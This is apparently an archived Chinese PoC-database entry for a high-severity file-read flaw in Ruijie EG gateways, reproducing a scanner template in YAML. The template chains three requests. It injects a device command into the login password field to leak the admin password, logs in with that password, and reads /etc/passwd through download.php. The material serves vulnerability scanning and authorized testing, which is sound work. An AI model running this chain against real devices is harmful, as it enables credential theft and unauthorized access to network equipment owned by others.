---
title: 'ruijie-eg-file-read: ruijie eg file read'
cve: ''
severity: 高危
type: ''
vendor: 锐捷
product: ruijie eg
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/ruijie-eg-file-read.yaml
biupoc_url: https://poc.biu.life/ti/k4ji_82BKsJDe3NyLd0A7-LMQJPgN76bwSR5AzpCPJZgR8CU9rrztlKyyLkltsSFLaqGc1AcVig
references:
- https://github.com/zhibx/fscan-Intranet
- https://www.ddosi.org/afrog/
- https://cve.imfht.com/poc_detail/053ff1efe5a927d3de4faf9da6ff4e957d20460b
- https://github.com/chaitin/xray-plugins/blob/main/poc/manual/ruijie-eg-file-read.yml
- https://nvd.nist.gov/vuln/detail/CVE-2024-46874
- https://claroty.com/team82/research/the-insecure-iot-cloud-strikes-again-rce-on-ruijie-cloud-connected-devices
- https://app.opencve.io/cve/?vendor=ruijie
---

# ruijie-eg-file-read: ruijie eg file read

> 数据来源：[BiuPoC](https://poc.biu.life/ti/k4ji_82BKsJDe3NyLd0A7-LMQJPgN76bwSR5AzpCPJZgR8CU9rrztlKyyLkltsSFLaqGc1AcVig) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：ruijie eg
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

ruijie eg file read

## PoC

```yaml
id: ruijie-eg-file-read

info:
  name: ruijie eg file read
  author: abbin777
  severity: high
  verified: true
  description: |-
    ruijie eg file read
  tags: ruijie,file-read
  created: 2023/08/13

rules:
  r0:
    request:
      method: POST
      path: /login.php
      body: |
        username=admin&password=admin?show+webmaster+user
    expression: response.status == 200 && response.content_type.contains("text/json")
    output:
      search: '"{\"data\":\".*admin\\s?(?P<password>[^\\\\\"]*)".bsubmatch(response.body)'
      password: search["password"]
  r1:
    request:
      method: POST
      path: /login.php
      body: |
        username=admin&password={{password}}
    expression: response.status == 200 && response.content_type.contains("text/json") && response.headers["set-cookie"].contains("user=admin") && response.body.bcontains(b"{\"data\":\"0\",\"status\":1}")
  r2:
    request:
      method: POST
      path: /download.php?a=read_txt
      body: |
        file=/etc/passwd
    expression: response.status == 200 && response.body.bcontains(b"\"status\":true,") && "root:.*?:[0-9]*:[0-9]*:".bmatches(response.body)
expression: r0() && r1() && r2()
```

独立文件：[`pocs/2025/2025_ruijie-eg-file-read-ruijie-eg-file-read.yaml`](../../pocs/2025/2025_ruijie-eg-file-read-ruijie-eg-file-read.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/ruijie-eg-file-read.yaml
- https://github.com/zhibx/fscan-Intranet
- https://www.ddosi.org/afrog/
- https://cve.imfht.com/poc_detail/053ff1efe5a927d3de4faf9da6ff4e957d20460b
- https://github.com/chaitin/xray-plugins/blob/main/poc/manual/ruijie-eg-file-read.yml
- https://nvd.nist.gov/vuln/detail/CVE-2024-46874
- https://claroty.com/team82/research/the-insecure-iot-cloud-strikes-again-rce-on-ruijie-cloud-connected-devices
- https://app.opencve.io/cve/?vendor=ruijie
